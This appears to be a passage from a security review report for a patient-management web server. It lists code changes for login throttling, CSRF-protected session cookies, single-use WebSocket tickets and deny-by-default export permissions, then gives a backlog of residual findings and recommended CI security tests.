| `crates/pm-server/src/main.rs` | Apply security-header layers; `into_make_service_with_connect_info` on both serve paths. |
| `crates/pm-server/src/api/auth_routes.rs` | Uniform Argon2 timing; generic 401 for locked accounts; per-IP throttle wired in. |
| `crates/pm-server/src/auth.rs` | `dummy_verify()` for the unknown-user path. |
| `crates/pm-server/src/throttle.rs` | **New** — `LoginThrottle` sliding-window per-IP counter. +4 tests. |
| `crates/pm-server/src/state.rs` | Attach `LoginThrottle` + `TicketStore` to `AppState`; `serving_tls` so the cookie's `Secure` flag follows the real transport. |
| `crates/pm-server/src/config.rs` | `max_failed_logins_per_ip` / `login_throttle_minutes` / `ws_ticket_ttl_seconds` (file + default). |
| `crates/pm-server/src/tickets.rs` | **New** — single-use, session-bound, hashed-key WS handshake tickets. +7 tests. |
| `crates/pm-server/src/ws.rs` | Handshake spends a `?ticket=`; the `?token=` form is refused. |
| `crates/pm-server/src/auth.rs` | `bearer_token()` / `load_by_hash()`; absent session row is 401, not 404. **M3-B:** `SESSION_COOKIE`/`CSRF_HEADER`, derived `csrf_token()`, `cookie_value()`, `Credential` + `present_credential()` (Bearer preferred), `is_state_changing()`, `constant_eq()`, `session_cookie()` / `clear_session_cookie()`; the extractor enforces the CSRF echo on cookie writes. +7 tests. |
| `crates/pm-server/src/api/auth_routes.rs` | `POST /api/auth/ws-ticket` (mint, audited). **M3-B:** login sets the session cookie + returns `csrf_token`; logout clears the cookie with the matching `Path`/`SameSite`; `/me` re-issues the CSRF token; the ticket binds to whichever transport presented the session. |
| `crates/pm-server/src/main.rs` | **M3-B:** pass `config.tls && !plain_http` into `AppState` as `serving_tls`. |
| `apps/ui/src/api.ts` | `wsTicket()`. **M3-B:** `pm.token` → `pm.csrf` (`getCsrf`/`setCsrf`), `x-csrf-token` on writes, `credentials: 'same-origin'`, no `authorization` header anywhere; `photoBlobUrl`/`exportBlobUrl` ride the cookie. |
| `apps/ui/src/hooks/useLive.ts` | Mint a ticket per (re)connect; never put the token in a URL. |
| `apps/ui/src/App.tsx` | **M3-B:** startup always calls `/api/auth/me` (no CSRF precondition) and restores the token from the session; `signOut` clears it. |
| `apps/ui/src/pages/Login.tsx` | **M3-B:** stores `res.csrf_token` instead of the session token. |
| `apps/ui/src/types.ts` | **M3-B:** `CurrentUser.csrf_token?`. |
| `crates/pm-server/tests/user_flows.rs` | WS ticket door tests (mint auth, `?token=` refused, single-use, ticket≠bearer) + the cookie/CSRF boundary test (flags, derived token, 403 with/without/wrong token, Bearer exempt & preferred, logout clears, old cookie dead). **M4:** `export_requires_the_flag_and_stays_inside_the_units_you_were_given` + `Api.put`. |
| `crates/pm-server/migrations/20261202000001_export_allowed.sql` | **New (M4)** — `users.export_allowed boolean NOT NULL DEFAULT false` + index. Deny-by-default; all existing accounts come back off. |
| `crates/pm-server/src/auth.rs` | **M4:** `AuthUser.export_allowed` + `may_export()` (admin implicit); loaded in `load_by_hash` and the login `AuthUser`. +1 test. |
| `crates/pm-server/src/api/export.rs` | **M4:** `may_export()` gate on **both** `registry()` and `export()`, checked **before** the dataset name resolves; `patients` now `scoped: true` via the stays `EXISTS`. |
| `crates/pm-server/src/api/admin.rs` | **M4:** `UserView.export_allowed` + `CreateUser.export_allowed`; `PUT /users/{id}/export` grant route (admin-only, refuses admins 400, audits `user.export.granted`/`user.export.revoked`). |
| `crates/pm-server/src/api/auth_routes.rs` | **M4:** `CurrentUser.export_allowed` (effective value via `may_export()`); login SELECT + `UserRow` carry the flag. |
| `crates/pm-server/src/modules.rs` | **M4:** test helper `user()` gained the `export_allowed` field. |
| `apps/ui/src/pages/Admin.tsx` | **M4:** `UsersTab` "Export autorisé" checkbox column (admin row checked + disabled with the implicit-admin tooltip). |
| `apps/ui/src/api.ts` | **M4:** `admin.setExportAllowed(id, allowed)`. |
| `apps/ui/src/types.ts` | **M4:** `CurrentUser.export_allowed`. |
| `apps/ui/src/locales/{fr,en,de,es,it,nl,pl}.ts` | **M4:** `admin.users.export` / `exportHint` / `exportAdminImplicit` in all 7 locales. |
| `crates/pm-server/src/api/patients.rs` | **M4 sibling:** `list` scoped by `visible_units` (any stay in a visible unit, same rule as the export); new audited `GET /search` (required term, capped, `patient.search` audit); `one` documented as deliberately unscoped; shared `collect_matches` / `patients_with_stay_in` / `patient_view`. |
| `apps/ui/src/api.ts` | **M4 sibling:** `api.patients(q)` routes an empty query to the scoped directory and a typed term to the audited `/api/patients/search`. |
| `crates/pm-server/tests/user_flows.rs` | **M4 sibling:** `the_patient_directory_is_scoped_and_the_cross_unit_lookup_is_audited`; `TESTS_TOTAL` 12 → 13. |

Tests: **193 pass, 0 fail** (103 core + 77 server unit + 13 live integration). Zero warnings.
CSP verified in Chromium against the real built bundle; the ticket handshake and the whole
cookie/CSRF matrix (403 / 403 / 200 / GET-200, `document.cookie === ""` with the header still sent,
session recovery after `localStorage.clear()`) verified in Chromium against the running server; the
M4 export gate and unit-scoping verified in Chromium (deny-by-default, admin implicit + disabled, grant
persists across a full reload); the M4-sibling patient-directory scoping verified in Chromium
(`car-coord` directory 7 vs `admin` 154; cross-unit and no-stay patients reachable only via the
audited `/search`, which the real Entries picker actually calls; blank/whitespace search → 400).

---

## 6. Residual findings — prioritized backlog

### Should fix (before/just after release)

_None outstanding._ M3-B (the last item in this bucket) is implemented and verified — see §2 M3-B.

**One follow-up worth scheduling:** the transition keeps `Authorization: Bearer` working alongside the
cookie (deliberate — non-UI clients and already-issued tokens must not break). Bearer is *not* a CSRF
risk and is preferred over a stray cookie, but it is a second credential surface, and the login
response still returns the raw token so those clients have something to present. Once you have
confirmed no non-UI client depends on it, drop Bearer from the extractor and stop returning `token`
from `/api/auth/login` — that removes the only remaining way to obtain a script-readable copy of the
session credential.

### Decision required

_None outstanding._ The last open item — whether to scope the patient *screen* as well as the export
(the M4 sibling) — was decided and implemented: `GET /api/patients` is unit-scoped by `visible_units`,
and cross-unit lookup for admission moved to a separate, term-required, audited `GET
/api/patients/search`. See §2 "M4 sibling" for the design, the deliberate non-scoping of
`GET /api/patients/{id}`, and the browser evidence.

### Hardening backlog (LOW)

- Tighten CORS `Any` → the known dev origin, gated behind a dev flag (the shipped build is
  same-origin and never uses it).
- Enforce role/scope **change** invalidates that user's existing sessions
  (`DELETE FROM sessions WHERE user_id=$1`).
- Password policy for created users is length≥10 only; consider NIST-style checks.
- MFA / re-auth for sensitive admin ops (user creation, role change, import, policy writes).
- Default DB URL with embedded dev credential (`postgres://pm:pm-dev@…`) is a committed dev
  default — ensure deployments always override it; consider separate migration vs runtime DB
  roles for hardened single-node installs.
- Dependency/supply-chain: add an automated `cargo audit`/`cargo deny` step to CI.

---

## 7. Recommended security tests (to add in CI)

- Header assertion: `curl -I` on `/` and an API path asserts CSP, `X-Frame-Options`,
  `X-Content-Type-Options`, `Referrer-Policy`, HSTS are present (a build-time guard).
- Per-IP throttle (now implemented — keep as a regression guard): from one IP, exceed
  `max_failed_logins_per_ip` bad logins → `429 too_many_requests` even for a correct password
  until the window decays; locked and wrong-password responses stay byte-identical (`401`).
- Photo object-level authz: request a photo for an order in a unit outside the caller's scope →
  403.
- Authz matrix: every `/api/admin/*`, import, policy-write, forms-authoring handler → non-admin
  403.
- Patient export scope (M4 — now covered): a granted unit-scoped coordinator exports `patients` →
  only units-in-scope rows; a patient whose only stay is outside the scope is absent; asking for an
  out-of-scope unit by name → 403; the admin export contains both (proves the exclusion is the
  scope, not an empty query). An ungranted account → 403 on every dataset, including a nonexistent
  name (flag-before-resolution).
- Patient directory scope (M4 sibling — now covered): a scoped coordinator's `GET /api/patients`
  excludes out-of-unit and no-stay patients; a `?q=` on the directory filters inside the scope and
  does not cross; `GET /api/patients/search` reaches the out-of-unit and no-stay patients (admission)
  and is audited, but refuses a blank/whitespace term → 400; the admin directory is unrestricted.
- WS: connect with a bad/absent **ticket** → handshake refused; `?token=` → refused; a spent ticket
  → refused; a ticket used as a Bearer credential → refused (all now covered in
  `permission_doors_hold`). Also assert broadcast payloads carry no PII.
- `check --deploy`-equivalent: a startup assertion that the security-header layers are installed.
